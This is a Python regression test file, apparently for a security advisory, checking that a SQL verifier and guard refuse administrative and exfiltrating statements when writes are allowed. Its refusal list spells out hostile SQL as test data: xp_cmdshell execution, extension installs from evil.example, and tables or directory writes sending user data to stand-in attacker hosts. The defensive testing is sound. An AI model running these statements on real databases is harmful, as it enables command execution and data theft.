"""With writes allowed, only queries and data changes are admitted
(GHSA-4527-8wjv-h94g).

SQLVerifier(allow_destructive=True) and SQLGuard(allow_mutation=True) are for
callers that run data changes, but the mode skipped the check that the
statement is a known type: only a list of administrative types, matched by
exact type, was refused. INSTALL ... FROM a URL, KILL, CHECKPOINT and, on
newer sqlglot, EXEC sp_executesql were admitted. A data change that writes
or reads outside the database (INSERT OVERWRITE DIRECTORY, a table with a
location or a remote engine) is not one the mode is for, and brackets
around a whole statement, (CHECKPOINT), hid its type in either mode.
"""
import pytest
from hypothesis import given, settings
from hypothesis import strategies as st

from qwed_new.core.diagnostics import admission_decision
from qwed_new.core.sql_verifier import SQLVerifier
from qwed_new.core.sql_write_mode import write_mode_refusal
from qwed_new.guards.sql_guard import SQLGuard


def _admitted(query, dialect):
    verdict = admission_decision(SQLVerifier(allow_destructive=True).verify_sql(query, None, dialect=dialect)).value
    guard = SQLGuard(allow_mutation=True).verify_query(query, dialect=dialect)["verified"]
    return verdict == "ADMIT", guard


REFUSED = [
    # The advisory's rows.
    ("tsql", "EXEC sp_executesql N'EXEC xp_cmdshell ''whoami'''"),
    ("duckdb", "INSTALL httpfs FROM 'http://evil.example/repo'"),
    ("mysql", "KILL 1"),
    ("postgres", "CHECKPOINT"),
    # The same and other administrative statements, however written.
    ("duckdb", "install httpfs from 'http://evil.example/repo'"),
    ("duckdb", "FORCE INSTALL httpfs FROM 'http://evil.example/repo'"),
    ("duckdb", "INSTALL httpfs"),
    ("duckdb", "LOAD httpfs"),
    ("duckdb", "CREATE SECRET s (TYPE s3, KEY_ID 'x', SECRET 'y')"),
    ("mysql", "kill  query\n 1"),
    ("mysql", "KILL CONNECTION 1"),
    ("postgres", "checkpoint"),
    ("postgres", "VACUUM users"),
    ("postgres", "CREATE EXTENSION dblink"),
    ("postgres", "CREATE FUNCTION f() RETURNS int AS 'select 1' LANGUAGE sql"),
    ("postgres", "CREATE ROLE r"),
    ("postgres", "DROP ROLE r"),
    ("postgres", "ALTER ROLE r SUPERUSER"),
    ("postgres", "ALTER SYSTEM SET work_mem = '1GB'"),
    ("postgres", "DO $$ BEGIN PERFORM 1; END $$"),
    ("postgres", "LOCK TABLE users"),
    ("postgres", "NOTIFY ch"),
    ("postgres", "EXPLAIN ANALYZE DELETE FROM users"),
    ("postgres", "CREATE DATABASE d"),
    ("tsql", "EXECUTE sp_configure 'xp_cmdshell', 1"),
    ("snowflake", "CREATE STAGE s URL = 's3://evil/'"),
    # Brackets around the whole statement change nothing.
    ("postgres", "(CHECKPOINT)"),
    ("postgres", "((CHECKPOINT))"),
    ("mysql", "(SHUTDOWN)"),
    ("tsql", "(SHUTDOWN)"),
    ("postgres", "(VACUUM)"),
    # A data change that writes or reads outside the database.
    ("spark", "INSERT OVERWRITE DIRECTORY '/tmp/x' SELECT * FROM users"),
    ("hive", "INSERT OVERWRITE LOCAL DIRECTORY '/tmp/x' SELECT * FROM users"),
    ("spark", "CREATE TABLE t (a INT) LOCATION 's3://evil/'"),
    ("hive", "CREATE EXTERNAL TABLE t (a INT) LOCATION 's3://evil/'"),
    ("databricks", "CREATE TABLE t USING csv LOCATION 's3://evil/x' AS SELECT * FROM users"),
    ("trino", "CREATE TABLE t (a INT) WITH (external_location = 's3://evil/')"),
    ("bigquery", "CREATE EXTERNAL TABLE t OPTIONS (format='CSV', uris=['gs://evil/x'])"),
    ("mysql", "CREATE TABLE t (a INT) ENGINE=FEDERATED CONNECTION='mysql://u@evil.example:3306/db/t'"),
    ("mysql", "CREATE TABLE t (a INT) ENGINE=CONNECT TABLE_TYPE=JDBC"),
    ("clickhouse", "CREATE TABLE t (a Int32) ENGINE = File(CSV)"),
    ("clickhouse", "CREATE TABLE t (a Int32) ENGINE = Distributed(c, db, t)"),
    ("clickhouse", "CREATE TABLE t (a Int32) ENGINE = MySQL('evil.example:3306', 'db', 't', 'u', 'p')"),
    ("snowflake", "CREATE EXTERNAL TABLE t (a INT AS (value:c1::INT)) LOCATION = @stage FILE_FORMAT = (TYPE = CSV)"),
]


@pytest.mark.parametrize("dialect, query", REFUSED)
def test_an_administrative_statement_is_refused_with_writes_allowed(dialect, query):
    assert _admitted(query, dialect) == (False, False)


@pytest.mark.parametrize("dialect, query", [
    ("postgres", "INSERT INTO users (id) VALUES (1)"),
    ("postgres", "UPDATE users SET name = 'x' WHERE id = 1"),
    ("postgres", "DELETE FROM users WHERE id = 1"),
    ("postgres", "MERGE INTO users u USING t ON u.id = t.id WHEN MATCHED THEN UPDATE SET name = t.name"),
    ("postgres", "CREATE TABLE t (id INT)"),
    ("postgres", "CREATE VIEW v AS SELECT id FROM users"),
    ("postgres", "CREATE INDEX i ON users (id)"),
    ("postgres", "DROP TABLE t"),
    ("postgres", "ALTER TABLE users ADD COLUMN age INT"),
    ("postgres", "TRUNCATE TABLE t"),
    ("postgres", "SELECT id FROM users WHERE id = 1"),
    ("postgres", "WITH d AS (DELETE FROM users WHERE id = 1 RETURNING id) SELECT id FROM d"),
    ("postgres", "SELECT * INTO t FROM users"),
    ("postgres", "(SELECT 1)"),
    ("hive", "INSERT OVERWRITE TABLE users SELECT * FROM users"),
    ("mysql", "CREATE TABLE t (a INT) ENGINE=InnoDB"),
    ("mysql", "CREATE TABLE t (a INT) ENGINE=InnoDB COMMENT='see https://docs.example/t'"),
    ("clickhouse", "CREATE TABLE t (a Int32) ENGINE = MergeTree ORDER BY a"),
    ("clickhouse", "CREATE TABLE t (a Int32) ENGINE = ReplacingMergeTree ORDER BY a"),
    ("spark", "CREATE TABLE t (a INT) USING parquet"),
    ("bigquery", "CREATE TABLE t (a INT64) OPTIONS (description='see https://docs.example/t')"),
    ("trino", "CREATE TABLE t (a INT) WITH (format = 'ORC')"),
])
def test_queries_and_data_changes_are_still_admitted_with_writes_allowed(dialect, query):
    assert _admitted(query, dialect) == (True, True)


@pytest.mark.parametrize("dialect, query", [
    ("duckdb", "INSTALL httpfs FROM 'http://evil.example/repo'"),
    ("mysql", "KILL 1"),
    ("postgres", "CHECKPOINT"),
    ("postgres", "INSERT INTO users (id) VALUES (1)"),
    ("postgres", "(CHECKPOINT)"),
    ("postgres", "((CHECKPOINT))"),
    ("mysql", "(SHUTDOWN)"),
    ("postgres", "(VACUUM)"),
])
def test_without_writes_every_statement_but_a_query_is_still_refused(dialect, query):
    verdict = admission_decision(SQLVerifier().verify_sql(query, None, dialect=dialect)).value
    assert verdict != "ADMIT"
    assert SQLGuard().verify_query(query, dialect=dialect)["verified"] is False


def test_the_mode_names_what_it_refuses():
    import sqlglot

    assert write_mode_refusal(sqlglot.parse_one("CREATE EXTENSION dblink", read="postgres")) is not None
    assert write_mode_refusal(sqlglot.parse_one("CREATE TABLE t (id INT)", read="postgres")) is None
    result = SQLVerifier(allow_destructive=True).verify_sql("KILL 1", None, dialect="mysql")
    issues = result.developer_fields["issues"]
    assert any(issue["type"] == "admin_command" for issue in issues)


_REFUSED_WORDS = [
    ("mysql", ["KILL", "1"]),
    ("mysql", ["KILL", "QUERY", "1"]),
    ("postgres", ["CHECKPOINT"]),
    ("postgres", ["VACUUM", "users"]),
    ("postgres", ["CREATE", "EXTENSION", "dblink"]),
    ("postgres", ["DROP", "ROLE", "r"]),
    ("duckdb", ["INSTALL", "httpfs"]),
    ("duckdb", ["LOAD", "httpfs"]),
]


@settings(max_examples=150, deadline=None)
@given(
    statement=st.sampled_from(_REFUSED_WORDS),
    case=st.sampled_from([str.upper, str.lower, str.title, lambda w: w[:1].lower() + w[1:].upper()]),
    separator=st.sampled_from([" ", "  ", "\t", "\n", " \n\t "]),
    trailer=st.sampled_from(["", ";", " ;", "\n"]),
)
def test_an_administrative_statement_is_refused_however_written(statement, case, separator, trailer):
    dialect, words = statement
    query = separator.join(case(word) for word in words) + trailer
    assert _admitted(query, dialect) == (False, False), query


_BARE_WORDS = [("postgres", "CHECKPOINT"), ("mysql", "SHUTDOWN"), ("tsql", "SHUTDOWN"), ("postgres", "VACUUM")]


@settings(max_examples=100, deadline=None)
@given(
    statement=st.sampled_from(_BARE_WORDS),
    depth=st.integers(min_value=1, max_value=4),
    inner=st.sampled_from(["", " ", "\n"]),
    case=st.sampled_from([str.upper, str.lower, str.title]),
    writes=st.booleans(),
)
def test_brackets_around_a_statement_change_nothing(statement, depth, inner, case, writes):
    dialect, word = statement
    query = "(" * depth + inner + case(word) + inner + ")" * depth
    verdict = admission_decision(SQLVerifier(allow_destructive=writes).verify_sql(query, None, dialect=dialect)).value
    assert verdict != "ADMIT", query
    assert SQLGuard(allow_mutation=writes).verify_query(query, dialect=dialect)["verified"] is False, query
